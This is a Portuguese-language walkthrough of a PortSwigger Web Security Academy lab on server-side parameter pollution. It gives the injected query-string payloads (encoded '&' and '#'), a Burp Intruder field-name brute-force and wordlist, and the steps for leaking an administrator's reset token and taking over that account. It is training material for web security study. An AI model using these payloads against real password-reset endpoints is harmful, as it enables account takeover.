# Lab 04 — Exploiting Server-Side Parameter Pollution in a Query String

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/api-testing/server-side-parameter-pollution/lab-exploiting-server-side-parameter-pollution-in-query-string  
**Categoria:** API Testing

## Objetivo
Fazer login como administrador explorando poluição de parâmetros server-side no endpoint de reset de senha, injetando o parâmetro `field=reset_token` para obter o token e resetar a senha.

## Vulnerabilidade
O endpoint `POST /forgot-password` recebe o parâmetro `username` e o repassa para uma API interna como parte de uma query string. Sem sanitização adequada, o atacante pode injetar parâmetros adicionais (usando `&`, URL-encoded como `%26`) ou truncar a query (usando `#`, URL-encoded como `%23`). Isso permite injetar parâmetros arbitrários na API interna, como `field=reset_token`, fazendo o servidor retornar o token de reset diretamente.

## Passos para resolver
1. Dispare um reset de senha para `administrator` e capture `POST /forgot-password`.
2. Injete parâmetro extra para confirmar vulnerabilidade:
   ```
   username=administrator%26x=y
   ```
   Resposta: `"Parameter 'x' is not supported"` — parâmetros extras são processados.
3. Trunce a query com `#`:
   ```
   username=administrator%23
   ```
   Resposta: `"Field not specified"` — revela que há um parâmetro `field` esperado.
4. Injete `field` com Burp Intruder para brute-force do nome do campo:
   ```
   username=administrator%26field=x%23
   ```
5. Quando `field=reset_token`, a resposta inclui o token.
6. Acesse o endpoint de reset com o token obtido.
7. Defina nova senha para o administrador, faça login e delete `carlos`.

## Payload / Script

**Confirmar injeção de parâmetro (servidor processa parâmetros extras):**
```
username=administrator%26x=y
```
(`%26` = `&` — injeta `&x=y` na query string da API interna)

**Truncar query (descobrir parâmetros adicionais necessários):**
```
username=administrator%23
```
(`%23` = `#` — trunca a query, removendo parâmetros que viriam depois)

**Brute-force do nome do campo (Burp Intruder):**
```
username=administrator%26field=§CAMPO§%23
```

Wordlist para `§CAMPO§` (wordlist "Server-side variable names" do Burp):
```
username, email, reset_token, token, password, id, key, secret, code, otp
```

**Acesso ao reset com token:**
```
GET /forgot-password?reset_token=TOKEN_OBTIDO HTTP/2
Host: SEU-LAB-ID.web-security-academy.net
```

## Por que funciona
A aplicação constrói uma URL interna como:
```
/internal-api/reset?username=VALOR_DO_USUARIO&field=email
```
Ao injetar `%26field=reset_token%23`, a URL se torna:
```
/internal-api/reset?username=administrator&field=reset_token#&field=email
```
O `#` (fragmento) trunca a URL no servidor interno — o parâmetro `&field=email` original é ignorado. O novo parâmetro `field=reset_token` instrui a API interna a retornar o token de reset em vez do email, expondo-o na resposta que chega ao atacante. A aplicação externo então retorna o token sem perceber que está vazando informação sensível.
